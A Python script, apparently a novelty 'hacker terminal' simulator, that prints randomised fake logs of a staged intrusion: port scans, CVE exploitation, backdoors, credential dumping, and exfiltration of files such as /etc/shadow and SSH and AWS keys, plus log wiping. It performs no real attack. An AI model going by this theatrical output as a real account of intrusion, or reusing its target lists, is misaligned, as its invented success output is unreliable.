#!/usr/bin/env python3
"""
╔═══════════════════════════════════════════════════════════════╗
║  ░▒▓ ULTIMATE HACKER TERMINAL v3.7.1 ▓▒░                      ║
║  [CLASSIFIED - TOP SECRET ACCESS REQUIRED]                    ║
╚═══════════════════════════════════════════════════════════════╝
"""

import os
import sys
import time
import random
import hashlib
import datetime
import string
import struct
import base64
import textwrap

E = chr(27)

class C:
    GREEN      = f"{E}[92m"
    DARK_GREEN = f"{E}[32m"
    RED        = f"{E}[91m"
    YELLOW     = f"{E}[93m"
    CYAN       = f"{E}[96m"
    MAGENTA    = f"{E}[95m"
    BLUE       = f"{E}[94m"
    WHITE      = f"{E}[97m"
    GRAY       = f"{E}[90m"
    BOLD       = f"{E}[1m"
    DIM        = f"{E}[2m"
    BLINK      = f"{E}[5m"
    RESET      = f"{E}[0m"
    UNDERLINE  = f"{E}[4m"
    ITALIC     = f"{E}[3m"
    BG_RED     = f"{E}[41m"
    BG_GREEN   = f"{E}[42m"
    BG_YELLOW  = f"{E}[43m"

def clear():
    os.system("clear" if os.name != "nt" else "cls")

def jitter(base=0.3, spread=0.15):
    return base + random.uniform(-spread, spread)

def pause(lo=0.15, hi=0.45):
    time.sleep(random.uniform(lo, hi))

def slow_print(text, color=C.GREEN, delay=0.045):
    i = 0
    while i < len(text):
        if text[i] == E:
            j = text.index("m", i) + 1 if "m" in text[i:] else i + 1
            sys.stdout.write(text[i:j])
            i = j
        else:
            sys.stdout.write(f"{color}{text[i]}{C.RESET}")
            sys.stdout.flush()
            i += 1
        time.sleep(delay + random.uniform(0, 0.012))
    print()

def banner():
    clear()
    art = f"""{C.RED}
    ██████╗ ██╗  ██╗ █████╗ ███╗   ██╗████████╗ ██████╗ ███╗   ███╗
    ██╔══██╗██║  ██║██╔══██╗████╗  ██║╚══██╔══╝██╔═══██╗████╗ ████║
    ██████╔╝███████║███████║██╔██╗ ██║   ██║   ██║   ██║██╔████╔██║
    ██╔═══╝ ██╔══██║██╔══██║██║╚██╗██║   ██║   ██║   ██║██║╚██╔╝██║
    ██║     ██║  ██║██║  ██║██║ ╚████║   ██║   ╚██████╔╝██║ ╚═╝ ██║
    ╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝   ╚═╝    ╚═════╝ ╚═╝     ╚═╝
    {C.GREEN}░▒▓▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒░{C.RESET}"""
    print(art)

def matrix_rain(duration=2.0):
    chars = "ᚠᚡᚢᚣᚤᚥᚦᚧᚨᚩᚪᚫᚬᚭ0123456789ABCDEFabcdef{}[]<>/:;@#$%&"
    end_time = time.time() + duration
    cols = 60
    while time.time() < end_time:
        line = "".join(random.choice(chars) for _ in range(cols))
        color = random.choice([C.GREEN, C.DARK_GREEN, C.CYAN])
        print(f"{color}{line}{C.RESET}", end="\r")
        time.sleep(0.05)

def fake_ip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))

def fake_hash():
    return hashlib.md5(str(random.random()).encode()).hexdigest()

def fake_mac():
    return ":".join(f"{random.randint(0,255):02x}" for _ in range(6))

def fake_hex(length=16):
    return "".join(random.choice("0123456789abcdef") for _ in range(length))

def fake_random_str(length=12):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))

def log_event(level, msg, source="SYSTEM"):
    now = datetime.datetime.now().strftime("%H:%M:%S.%f")[:-3]
    colors = {
        "INFO": C.GREEN, "WARN": C.YELLOW, "CRIT": C.RED,
        "SCAN": C.CYAN, "AUTH": C.MAGENTA, "NET": C.WHITE,
        "DBUG": C.GRAY, "SHLL": C.BLUE, "PASS": C.MAGENTA,
        "WIFI": C.CYAN, "PHSH": C.YELLOW, "SQL": C.RED,
        "DDOS": C.RED, "INJT": C.MAGENTA,
    }
    color = colors.get(level, C.GREEN)
    prefix = f"{C.GRAY}[{now}]{C.RESET}"
    lvl = f"{color}[{level:>4}]{C.RESET}"
    src = f"{C.DIM}{source:<12}{C.RESET}"
    print(f"  {prefix} {lvl} {src} {color}{msg}{C.RESET}")

def progress_bar(length=45, color=C.RED, min_speed=0.05, max_speed=0.15):
    for i in range(length):
        filled = "█" * (i + 1) + "░" * (length - 1 - i)
        pct = int((i + 1) / length * 100)
        print(f"  {color}{filled} {pct:3d}%{C.RESET}", end="\r")
        sys.stdout.flush()
        speed = random.uniform(min_speed, max_speed)
        if random.random() < 0.08:
            speed += random.uniform(0.15, 0.4)
        time.sleep(speed)
    print()

def separator(char="═", length=65, color=C.GREEN):
    print(f"  {color}{char * length}{C.RESET}")

def section_header(title, color=C.GREEN):
    separator("═", 65, color)
    slow_print(f"  {C.BOLD}{title}{C.RESET}", color, 0.025)
    separator("═", 65, color)
    print()
    pause(1.0, 0.4)

# ══════════════════════════════════════════════════════════════
#  BOOT SEQUENCE
# ══════════════════════════════════════════════════════════════

def boot_sequence():
    banner()
    time.sleep(0.3)

    print(f"\n  {C.DIM}Initializing kernel modules...{C.RESET}")
    time.sleep(jitter(1.0, 0.3))
    print(f"  {C.DIM}Loading encrypted tunnel driver...{C.RESET}")
    time.sleep(jitter(0.8, 0.25))
    print(f"  {C.DIM}Spoofing MAC address... {C.GREEN}done{C.RESET}")
    time.sleep(jitter(0.7, 0.2))
    print(f"  {C.DIM}Routing through {random.randint(3,7)} Tor nodes... {C.GREEN}done{C.RESET}")
    time.sleep(jitter(0.8, 0.25))
    print(f"  {C.DIM}Establishing encrypted channel [{fake_hex(8)}]... {C.GREEN}done{C.RESET}")
    time.sleep(jitter(0.7, 0.2))

    print()
    print(f"  {C.CYAN}{'─'*54}{C.RESET}")
    print(f"  {C.BOLD}SYSTEM INFO{C.RESET}")
    print(f"  {C.CYAN}{'─'*54}{C.RESET}")
    print(f"  {C.DIM}Hostname:{C.RESET}  node-{random.randint(100,999)}.darknet.internal")
    print(f"  {C.DIM}User:{C.RESET}     root (uid=0)")
    print(f"  {C.DIM}Interface:{C.RESET} eth0 [{fake_mac()}]")
    print(f"  {C.DIM}Gateway:{C.RESET}   {fake_ip()}")
    print(f"  {C.DIM}DNS:{C.RESET}       1.1.1.1, 8.8.8.8")
    print(f"  {C.DIM}Tunnel:{C.RESET}    Tor exit → {fake_ip()}")
    print(f"  {C.DIM}Uptime:{C.RESET}    {random.randint(12,872)}h {random.randint(0,59)}m")
    print(f"  {C.DIM}Session:{C.RESET}   {fake_hash()[:32]}")
    print(f"  {C.CYAN}{'─'*54}{C.RESET}")
    pause(1.2, 0.5)

    print(f"\n  {C.GREEN}[✓] All systems operational.{C.RESET}")
    pause(0.7, 0.2)
    print(f"  {C.GREEN}[✓] Anonymity layer active.{C.RESET}")
    pause(0.55, 0.2)
    print(f"  {C.GREEN}[✓] Ready for engagement.{C.RESET}")
    pause(0.9, 0.3)

# ══════════════════════════════════════════════════════════════
#  MENU
# ══════════════════════════════════════════════════════════════

def show_menu():
    print(f"\n  {C.BOLD}{C.RED}  SELECT OPERATION{C.RESET}")
    print(f"  {C.CYAN}{'─'*54}{C.RESET}")
    print(f"  {C.GREEN}[1]{C.RESET}  Full Operation  — Complete attack chain")
    print(f"  {C.GREEN}[2]{C.RESET}  Network Recon   — Discover hosts & scan ports")
    print(f"  {C.GREEN}[3]{C.RESET}  Exploit Framework — CVE exploitation chain")
    print(f"  {C.GREEN}[4]{C.RESET}  Password Cracker — Hash brute-force simulation")
    print(f"  {C.GREEN}[5]{C.RESET}  DDoS Simulator  — Volumetric attack simulation")
    print(f"  {C.GREEN}[6]{C.RESET}  WiFi Scanner    — Wireless network discovery")
    print(f"  {C.GREEN}[7]{C.RESET}  Phishing Kit    — Social engineering payload gen")
    print(f"  {C.GREEN}[8]{C.RESET}  Reverse Shell   — Interactive shell generator")
    print(f"  {C.GREEN}[9]{C.RESET}  SQL Injection   — Database exploitation tool")
    print(f"  {C.GREEN}[C]{C.RESET}  Credits         — About this tool")
    print(f"  {C.GREEN}[0]{C.RESET}  Exit            — Terminate session")
    print(f"  {C.CYAN}{'─'*54}{C.RESET}")
    print()

def ask_target(prompt="Enter target IP"):
    print(f"  {C.YELLOW}»{C.RESET} {prompt}: ", end="")
    sys.stdout.flush()
    target = input().strip()
    return target if target else fake_ip()

# ══════════════════════════════════════════════════════════════
#  MODULE 1: FULL OPERATION (existing 4-phase)
# ══════════════════════════════════════════════════════════════

def phase1_recon():
    section_header("PHASE 1: RECONNAISSANCE & NETWORK SCANNING", C.GREEN)

    log_event("INFO", "Initializing network interface eth0...")
    pause(1.0, 0.4)
    log_event("INFO", f"Binding to interface: {fake_mac()}")
    pause(0.7, 0.2)
    log_event("INFO", f"Kernel version: {random.choice(['5.15.0', '6.1.0', '6.5.0'])}-generic")
    pause(0.4, 0.15)
    log_event("SCAN", "Loading nmap script engine (NSE)...")
    pause(0.7, 0.2)
    log_event("SCAN", "ARP broadcast sent to 255.255.255.255")
    pause(0.9, 0.3)

    print(f"\n  {C.CYAN}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}ARP TABLE DISCOVERY{C.RESET}")
    print(f"  {C.CYAN}{'─'*60}{C.RESET}")

    targets = []
    for i in range(8):
        ip = fake_ip()
        mac = fake_mac()
        targets.append(ip)
        log_event("SCAN", f"Host discovered: {ip}  [{mac}]", "ARP_SCAN")
        pause(0.55, 0.2)

    pause(1.0, 0.4)
    print()
    log_event("INFO", f"Discovered {len(targets)} live hosts on 10.0.0.0/24 subnet")
    pause(1.0, 0.4)

    print()
    log_event("INFO", "Verifying targets with TCP SYN probe...")
    pause(1.0, 0.4)
    log_event("INFO", f"All {len(targets)} hosts responding to ICMP/TCP")
    pause(0.5, 0.2)
    log_event("SCAN", f"Port scan initiated on {len(targets)} targets (top 1000 ports)...")
    pause(0.9, 0.3)

    open_ports = {22: "SSH", 80: "HTTP", 443: "HTTPS", 3306: "MySQL",
                  8080: "HTTP-ALT", 8443: "HTTPS-ALT", 27017: "MONGO",
                  5432: "POSTGRES", 6379: "REDIS", 9200: "ELASTIC"}
    port_findings = {}
    for ip in targets[:4]:
        print(f"\n  {C.DIM}Scanning {ip}...{C.RESET}")
        pause(0.9, 0.3)
        ports = random.sample(list(open_ports.keys()), random.randint(2, 5))
        port_findings[ip] = ports
        for p in sorted(ports):
            state = random.choices(["open", "open", "open", "filtered"], weights=[70, 10, 10, 10])[0]
            log_event("SCAN", f"  Port {p:<6} → {state:<8} ({open_ports[p]})", "NMAP")
            pause(0.35, 0.12)

    pause(0.7, 0.2)
    print()
    log_event("WARN", f"Scan complete. {sum(len(v) for v in port_findings.values())} open ports found", "NMAP")
    pause(0.9, 0.3)
    log_event("CRIT", "Vulnerable services detected — escalation authorized", "NMAP")
    pause(0.5, 0.2)
    log_event("WARN", f"OS fingerprint: {random.choice(['Linux 5.x (97%)', 'FreeBSD 13.x (89%)', 'Linux 6.x (94%)'])}", "NMAP")
    return targets, port_findings

def phase2_exploit(targets, ports):
    section_header("PHASE 2: EXPLOITATION & VULNERABILITY CHAIN", C.RED)

    exploits = [
        ("CVE-2024-3094", "XZ Utils backdoor (Privilege Escalation)", "HIGH"),
        ("CVE-2024-21762", "FortiOS Out-of-Bound Write (RCE)", "CRITICAL"),
        ("CVE-2023-44487", "HTTP/2 Rapid Reset (DoS)", "HIGH"),
        ("CVE-2024-1709", "ConnectWise ScreenConnect Auth Bypass", "CRITICAL"),
        ("CVE-2023-46805", "Ivanti Connect Secure SSRF", "CRITICAL"),
    ]

    for i, (cve, desc, sev) in enumerate(exploits[:3]):
        log_event("CRIT", f"Selecting exploit: {cve} — {desc}", "EXPLOIT")
        pause(1.0, 0.4)
        log_event("WARN", f"Severity: {sev} | Generating payload...", "EXPLOIT")
        pause(0.9, 0.3)
        log_event("DBUG", f"Shellcode: \\x31\\xc0\\x48\\xbb...[{fake_hex(12)}]", "EXPLOIT")
        pause(0.7, 0.2)

        payload_size = random.randint(1024, 8192)
        progress_bar(45, C.RED, 0.03, 0.10)

        pause(0.5, 0.2)
        log_event("CRIT", f"Payload injected ({payload_size} bytes) → {targets[i]}", "EXPLOIT")
        pause(1.0, 0.4)

        log_event("DBUG", f"Waiting for callback on port {random.randint(40000,60000)}...", "EXPLOIT")
        pause(1.0, 0.4)

        fake_shell_tokens = [
            f"uid=0(root) gid=0(root) groups=0(root)",
            f"Linux target-{random.randint(100,999)} 6.5.0-generic #{random.randint(1,50)} SMP",
            f"Session established via encrypted tunnel [{fake_hex(8)}]",
            f"SELinux status: disabled",
            f"Kernel: Debian 6.5.0-{random.randint(10,40)}-amd64",
        ]
        for token in fake_shell_tokens:
            log_event("AUTH", token, "SHELL")
            pause(0.4, 0.15)

        pause(0.55, 0.2)
        log_event("CRIT", f"Root shell confirmed on {targets[i]}", "EXPLOIT")
        pause(0.9, 0.3)
        print()

def phase3_persistence():
    section_header("PHASE 3: PERSISTENCE & LATERAL MOVEMENT", C.YELLOW)

    log_event("CRIT", "Dropping backdoor payload...", "PERSIST")
    pause(1.0, 0.4)

    backdoor_paths = [
        ("/usr/lib/systemd/.hidden/.service", "systemd service"),
        ("/var/tmp/.cache/.update", "binary"),
        ("/etc/cron.d/.systemd-timer", "cron job"),
        ("/dev/shm/.xsession", "shared memory loader"),
        ("/usr/local/bin/.helper", "LD_PRELOAD hijack"),
    ]
    for path, kind in backdoor_paths:
        pause(0.55, 0.2)
        log_event("CRIT", f"Backdoor planted: {path} [{kind}]", "PERSIST")
    pause(0.7, 0.2)

    print()
    log_event("WARN", "Configuring C2 beacon (callback every 30s)...", "C2")
    pause(0.9, 0.3)
    c2_ip = fake_ip()
    c2_port = random.choice([443, 8443, 4443])
    log_event("INFO", f"C2 Server: {c2_ip}:{c2_port} (TLS 1.3, ECDHE)", "C2")
    pause(0.7, 0.2)
    log_event("INFO", f"Beacon ID: {fake_hash()[:16]}", "C2")
    pause(0.4, 0.15)
    log_event("INFO", f"Jitter: {random.randint(5,25)}% | Sleep: 30s", "C2")
    pause(0.7, 0.2)
    log_event("INFO", f"Domain fronting via {random.choice(['Cloudflare', 'Fastly', 'Akamai'])} CDN", "C2")
    pause(0.9, 0.3)

    print()
    log_event("SCAN", "Initiating lateral movement across subnet...", "MOVEMENT")
    pause(1.0, 0.4)
    log_event("DBUG", "Loading credential pairs from memory dump...", "MOVEMENT")
    pause(1.0, 0.4)

    services = [
        ("Mimikatz", "Credential harvesting from LSASS memory", 0.7),
        ("PsExec", "Remote code execution via SMB pipe", 0.5),
        ("WMI", "Living-off-the-land lateral pivot", 0.5),
        ("RDP", "Pass-the-Hash session hijack", 0.6),
        ("Kerberos", "Golden ticket injection (TGT forging)", 0.8),
    ]
    for tool, desc, delay in services:
        log_event("CRIT", f"{tool}: {desc}", "LATERAL")
        pause(delay, 0.25)

    pause(0.7, 0.2)
    print()
    log_event("CRIT", "Dumping credential store...", "CRED")
    pause(0.9, 0.3)

    print(f"  {C.RED}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}{C.RED}  EXFILTRATED CREDENTIALS:{C.RESET}")
    print(f"  {C.RED}{'─'*60}{C.RESET}")
    creds = [
        ("admin@corp.local", fake_hash()[:24]),
        ("svc_sql@corp.local", fake_hash()[:24]),
        ("root@prod-db-01", fake_hash()[:20]),
        ("deploy@ci-runner", fake_hash()[:20]),
        ("backup@nas-02", fake_hash()[:24]),
        ("svc_ldap@corp.local", fake_hash()[:24]),
    ]
    for user, pwd in creds:
        print(f"  {C.YELLOW}{user:<26}{C.RESET}  {C.RED}{pwd}{C.RESET}")
        pause(0.35, 0.12)
    print(f"  {C.RED}{'─'*60}{C.RESET}")
    pause(0.7, 0.2)
    log_event("CRIT", f"{len(creds)} credential pairs harvested", "CRED")
    pause(0.7, 0.2)
    log_event("WARN", "Cracking remaining hashes (GPU-accelerated)...", "CRACK")
    pause(1.3, 0.4)
    log_event("INFO", f"Recovered {random.randint(2,5)} additional passwords via rule-based mutation", "CRACK")

def phase4_exfil():
    section_header("PHASE 4: DATA EXFILTRATION & COVERING TRACKS", C.MAGENTA)

    files = [
        ("/etc/shadow", "shadow passwords"), ("/etc/passwd", "user database"),
        ("/var/log/auth.log", "auth log"), ("/opt/secrets/env.prod", "prod secrets"),
        ("/home/admin/.ssh/id_rsa", "SSH key"), ("/data/db/production.bson", "MongoDB"),
        ("/etc/ssl/private/server.key", "TLS key"), ("/root/.aws/credentials", "AWS keys"),
    ]

    print(f"  {C.MAGENTA}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}{C.MAGENTA}  FILES STAGED FOR EXFILTRATION:{C.RESET}")
    print(f"  {C.MAGENTA}{'─'*60}{C.RESET}")
    total = 0
    for f, desc in files:
        size = random.randint(512, 5242880)
        total += size
        log_event("CRIT", f"{f:<38} {size:>10,} bytes  [{desc}]", "EXFIL")
        pause(0.3, 0.1)
    print(f"  {C.MAGENTA}{'─'*60}{C.RESET}")

    pause(0.7, 0.2)
    log_event("CRIT", f"Total exfil size: {total:,} bytes", "EXFIL")
    pause(1.0, 0.4)

    print()
    log_event("WARN", "Uploading to dead drop via encrypted channel...", "EXFIL")
    pause(0.7, 0.2)
    progress_bar(35, C.MAGENTA, 0.05, 0.14)
    pause(0.5, 0.2)
    log_event("CRIT", "Upload complete. Verifying integrity...", "EXFIL")
    pause(0.9, 0.3)
    log_event("INFO", f"SHA-256: {fake_hash()}", "EXFIL")

    print()
    pause(1.0, 0.4)
    log_event("WARN", "Purging logs and forensic artifacts...", "COVER")
    pause(0.9, 0.3)

    for log_msg in [
        "Clearing /var/log/auth.log", "Wiping bash_history for all users",
        "Removing cron jobs (crontab -r)", "Clearing audit logs (auditd -k)",
        "Overwriting /tmp and /var/tmp", "Dropping timestomps on modified files",
        "Shredding staged exfil directory", "Clearing kernel ring buffer (dmesg)",
        "Flushing iptables rule cache",
    ]:
        log_event("WARN", log_msg, "SHRED")
        pause(0.45, 0.15)

    print()
    pause(0.5, 0.2)
    log_event("CRIT", "Deploying evasion countermeasures...", "EVADE")
    pause(1.0, 0.4)
    log_event("CRIT", "Disabling IDS/IPS alerts (snort, suricata, ossec)...", "EVADE")
    pause(0.9, 0.3)
    log_event("CRIT", "Killing security monitoring processes...", "EVADE")
    pause(1.0, 0.4)
    log_event("CRIT", "Deploying rootkit module → /lib/modules/", "EVADE")
    pause(1.0, 0.4)
    log_event("CRIT", "Installing LD_PRELOAD hook for syscalls", "EVADE")
    pause(0.5, 0.2)
    log_event("WARN", f"Rootkit checksum: {fake_hex(32)}", "EVADE")
    pause(0.8, 0.3)
    log_event("INFO", "All traces obscured. Forensic timeline corrupted.", "EVADE")

def run_full_operation():
    targets, ports = phase1_recon()
    input(f"\n  {C.DIM}[Press ENTER to continue to exploitation]{C.RESET}\n")
    phase2_exploit(targets, ports)
    input(f"\n  {C.DIM}[Press ENTER to continue to persistence]{C.RESET}\n")
    phase3_persistence()
    input(f"\n  {C.DIM}[Press ENTER to continue to exfiltration]{C.RESET}\n")
    phase4_exfil()
    input(f"\n{C.DIM}  [Press ENTER to finalize]{C.RESET}\n")
    finale("Operation complete. All phases executed.")

# ══════════════════════════════════════════════════════════════
#  MODULE 2: NETWORK RECON
# ══════════════════════════════════════════════════════════════

def run_network_recon():
    section_header("NETWORK RECONNAISSANCE", C.CYAN)

    target = ask_target("Enter subnet (e.g. 10.0.0.0/24)")
    log_event("INFO", f"Target subnet: {target}", "RECON")
    pause(1.0, 0.4)

    log_event("SCAN", "Initializing ARP scanner...", "RECON")
    pause(0.9, 0.3)
    log_event("SCAN", "Sending ARP requests to broadcast domain...", "RECON")
    pause(0.9, 0.3)

    print(f"\n  {C.CYAN}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}DISCOVERED HOSTS{C.RESET}")
    print(f"  {C.CYAN}{'─'*60}{C.RESET}")

    hosts = []
    for i in range(random.randint(6, 12)):
        ip = fake_ip()
        mac = fake_mac()
        vendor = random.choice(["Cisco", "Intel", "Realtek", "Broadcom", "华为", "Dell", "HP"])
        hostname = random.choice(["srv", "db", "web", "app", "nas", "fw", "wkst"]) + f"-{random.randint(1,99)}"
        os_guess = random.choice(["Linux 6.x", "Windows 11", "FreeBSD 14", "macOS 14", "Debian 12"])
        hosts.append((ip, mac, vendor, hostname, os_guess))
        log_event("SCAN", f"{ip:<16} [{mac}]  {vendor:<10}  {hostname:<10}  {os_guess}", "ARP")
        pause(0.25, 0.1)

    print(f"  {C.CYAN}{'─'*60}{C.RESET}")
    pause(0.7, 0.2)
    print()
    log_event("INFO", f"Discovered {len(hosts)} live hosts", "RECON")
    pause(1.0, 0.4)

    log_event("SCAN", "Running TCP SYN scan on all discovered hosts...", "RECON")
    pause(0.9, 0.3)

    port_services = {
        21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
        80: "HTTP", 110: "POP3", 111: "RPC", 135: "MSRPC", 139: "NetBIOS",
        143: "IMAP", 443: "HTTPS", 445: "SMB", 993: "IMAPS", 995: "POP3S",
        1433: "MSSQL", 1521: "Oracle", 3306: "MySQL", 3389: "RDP",
        5432: "PostgreSQL", 5900: "VNC", 6379: "Redis", 8080: "HTTP-ALT",
        8443: "HTTPS-ALT", 9200: "Elasticsearch", 27017: "MongoDB",
        5601: "Kibana", 9090: "Prometheus",
    }

    all_open = {}
    for ip, mac, _, _, _ in hosts[:6]:
        num_ports = random.randint(2, 6)
        ports = random.sample(list(port_services.keys()), num_ports)
        all_open[ip] = [(p, port_services[p]) for p in sorted(ports)]

        print(f"\n  {C.DIM}Scanning {ip} ({num_ports} ports)...{C.RESET}")
        pause(1.0, 0.4)
        for p, svc in all_open[ip]:
            state = random.choices(["open", "open", "open", "filtered"], weights=[70, 10, 10, 10])[0]
            banner_info = ""
            if state == "open" and random.random() < 0.4:
                banners = [
                    f"SSH-2.0-OpenSSH_{random.randint(7,9)}.p1", f"Apache/{random.choice(['2.4.58', '2.4.59', '2.4.61'])}",
                    f"nginx/{random.choice(['1.24.0', '1.25.3', '1.26.0'])}", f"PostgreSQL {random.choice(['14.10', '15.5', '16.1'])}",
                    f"MySQL {random.choice(['8.0.35', '8.0.36', '8.1.0'])}", f"MongoDB {random.choice(['6.0.12', '7.0.4'])}",
                    f"Redis {random.choice(['7.2.3', '7.2.4'])}", f"Elasticsearch {random.choice(['8.11.1', '8.12.0'])}",
                ]
                banner_info = f"  {C.DIM}({random.choice(banners)}){C.RESET}"
            log_event("SCAN", f"  {p:<6} → {state:<8} {svc:<16}{banner_info}", "NMAP")
            pause(0.18, 0.08)

    print()
    total = sum(len(v) for v in all_open.values())
    log_event("WARN", f"Scan complete. {total} open ports across {len(all_open)} hosts", "NMAP")
    pause(0.5, 0.2)
    log_event("INFO", f"Potential targets: {random.randint(2,4)} high-value hosts identified", "RECON")
    pause(0.7, 0.2)
    log_event("INFO", "Results saved to /tmp/recon_results.xml", "RECON")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 3: EXPLOIT FRAMEWORK
# ══════════════════════════════════════════════════════════════

def run_exploit_framework():
    section_header("EXPLOIT FRAMEWORK", C.RED)

    target = ask_target("Enter target IP")
    log_event("CRIT", f"Target: {target}", "EXPLOIT")
    pause(1.0, 0.4)

    log_event("INFO", "Loading exploit database (14,837 modules)...", "EXPLOIT")
    pause(1.0, 0.4)
    log_event("SCAN", f"Running service fingerprint on {target}...", "EXPLOIT")
    pause(0.8, 0.25)

    services_found = random.sample([
        ("Apache/2.4.58", 80, "CVE-2024-XXXX"), ("OpenSSH 9.2", 22, "CVE-2023-XXXX"),
        ("MySQL 8.0.35", 3306, "CVE-2024-XXXX"), ("Redis 7.2.3", 6379, "CVE-2024-XXXX"),
        ("PostgreSQL 15.5", 5432, "CVE-2023-XXXX"), ("nginx 1.25.3", 8080, "CVE-2024-XXXX"),
    ], k=random.randint(3, 5))

    print(f"\n  {C.RED}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}{C.RED}  SERVICES DETECTED:{C.RESET}")
    print(f"  {C.RED}{'─'*60}{C.RESET}")
    for svc, port, cve in services_found:
        log_event("CRIT", f"  :{port:<5}  {svc:<20}  {cve}", "FINGERPRINT")
        pause(0.55, 0.2)
    print(f"  {C.RED}{'─'*60}{C.RESET}")

    pause(0.9, 0.3)
    print()
    log_event("CRIT", "Selecting optimal exploit chain...", "EXPLOIT")
    pause(1.0, 0.4)
    log_event("WARN", f"Best match: {services_found[0][2]} (reliability: {random.randint(85,98)}%)", "EXPLOIT")
    pause(0.9, 0.3)

    print()
    log_event("DBUG", "Generating polymorphic shellcode...", "EXPLOIT")
    pause(1.0, 0.4)
    log_event("DBUG", f"Payload: {random.choice(['x86/x64', 'meterpreter', 'shell_reverse_tcp', 'python/meterpreter'])}", "EXPLOIT")
    pause(0.7, 0.2)
    log_event("DBUG", f"Encoder: {random.choice(['shikata_ga_nai', 'alpha_mixed', 'avoid_underscore'])}", "EXPLOIT")
    pause(0.7, 0.2)
    log_event("DBUG", f"NOP sled: {random.randint(16,256)} bytes", "EXPLOIT")
    pause(1.0, 0.4)

    print()
    log_event("CRIT", f"Sending exploit to {target}...", "EXPLOIT")
    pause(0.7, 0.2)
    progress_bar(50, C.RED, 0.03, 0.08)

    pause(0.9, 0.3)
    log_event("CRIT", f"Exploit delivered ({random.randint(2048,16384)} bytes)", "EXPLOIT")
    pause(1.0, 0.4)

    log_event("DBUG", "Waiting for reverse handler...", "EXPLOIT")
    pause(1.2, 0.4)

    print()
    print(f"  {C.GREEN}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}{C.GREEN}  METERPRETER SESSION OBTAINED{C.RESET}")
    print(f"  {C.GREEN}{'─'*60}{C.RESET}")
    pause(0.7, 0.2)

    meterpreter_info = [
        f"Session  : {random.randint(1,20)} ({fake_ip()}:{random.randint(40000,60000)} → {target}:{random.choice([80,443,8080])})",
        f"Platform : {random.choice(['linux/x64', 'linux/x86', 'python/meterpreter/reverse_tcp'])}",
        f"Type     : meterpreter",
        f"UID      : {fake_hash()[:8]}",
    ]
    for info in meterpreter_info:
        log_event("AUTH", info, "METERPRETER")
        pause(0.35, 0.12)

    print(f"  {C.GREEN}{'─'*60}{C.RESET}")
    pause(0.5, 0.2)
    log_event("CRIT", f"Meterpreter session {random.randint(1,5)} opened on {target}", "EXPLOIT")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 4: PASSWORD CRACKER
# ══════════════════════════════════════════════════════════════

def run_password_cracker():
    section_header("PASSWORD CRACKER", C.MAGENTA)

    log_event("INFO", "Initializing hash cracker...", "CRACK")
    pause(1.0, 0.4)

    hashes_to_crack = []
    for i in range(random.randint(5, 8)):
        h = fake_hash()
        user = random.choice(["admin", "root", "sysadmin", "deploy", "backup", "svc_api", "jdoe", "operator"])
        domain = random.choice(["corp.local", "internal.corp", "dc01.local", "ad.corp.com"])
        hashes_to_crack.append((f"{domain}/{user}", h, random.choice(["NTLM", "MD5", "SHA-256", "bcrypt"])))

    print(f"\n  {C.MAGENTA}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}{C.MAGENTA}  LOADED HASHES:{C.RESET}")
    print(f"  {C.MAGENTA}{'─'*60}{C.RESET}")
    for user, h, algo in hashes_to_crack:
        log_event("CRIT", f"  {user:<26} [{algo}]  {h}", "CRACK")
        pause(0.25, 0.1)
    print(f"  {C.MAGENTA}{'─'*60}{C.RESET}")
    pause(0.5, 0.2)
    print()

    log_event("INFO", f"Loaded {len(hashes_to_crack)} hashes", "CRACK")
    pause(0.7, 0.2)

    mode = random.choice(["dictionary", "rule-based", "mask", "hybrid"])
    log_event("WARN", f"Attack mode: {mode} — loading wordlist...", "CRACK")
    pause(0.9, 0.3)

    wordlists = [
        f"/usr/share/wordlists/rockyou.txt ({random.randint(14000000,14400000):,} entries)",
        f"/opt/seclists/Common-Credentials/top-20-common-SSH-passwords.txt",
        f"/opt/wordlists/passwords-{random.randint(1,50)}k.txt ({random.randint(30000,50000):,} entries)",
    ]
    log_event("INFO", f"Wordlist: {random.choice(wordlists)}", "CRACK")
    pause(1.0, 0.4)

    rules = ["best64.rule", "d3ad0ne.rule", "toggles1-4.rule", "rockyou-30000.rule"]
    log_event("INFO", f"Rules loaded: {random.choice(rules)} ({random.randint(30,100)} rules)", "CRACK")
    pause(0.9, 0.3)

    print()
    log_event("CRIT", "Starting brute-force attack...", "CRACK")
    pause(0.5, 0.2)

    speed = random.randint(800000, 2500000)
    log_event("INFO", f"GPU-accelerated: {speed:,} hashes/sec ({random.choice(['NVIDIA RTX 4090', 'AMD RX 7900 XTX', '2x NVIDIA A100'])})", "CRACK")
    pause(1.0, 0.4)

    print()
    progress_bar(50, C.MAGENTA, 0.025, 0.07)

    pause(0.5, 0.2)
    cracked = []
    for user, h, algo in hashes_to_crack:
        if random.random() < 0.75:
            pwd = random.choice([
                "P@ssw0rd!", "Admin123", "Welcome1", "Summer2024!",
                "Qwerty123", "Letmein1", "Changeme1", "Passw0rd!",
                "Hunter2!", "Tr0ub4dor&3", "correcthorsebatterystaple",
                "Sup3rS3cur3!", "Root@2024", "il0vemyj0b",
            ])
            cracked.append((user, h, pwd, algo))
            log_event("CRIT", f"CRACKED  {user:<26} → {C.YELLOW}{pwd}{C.RESET}", "CRACK")
            pause(0.7, 0.2)
        else:
            log_event("WARN", f"FAILED   {user:<26} — hash not in wordlist", "CRACK")
            pause(0.7, 0.2)

    print()
    pause(0.7, 0.2)
    log_event("CRIT", f"Cracked {len(cracked)}/{len(hashes_to_crack)} hashes", "CRACK")
    pause(0.7, 0.2)
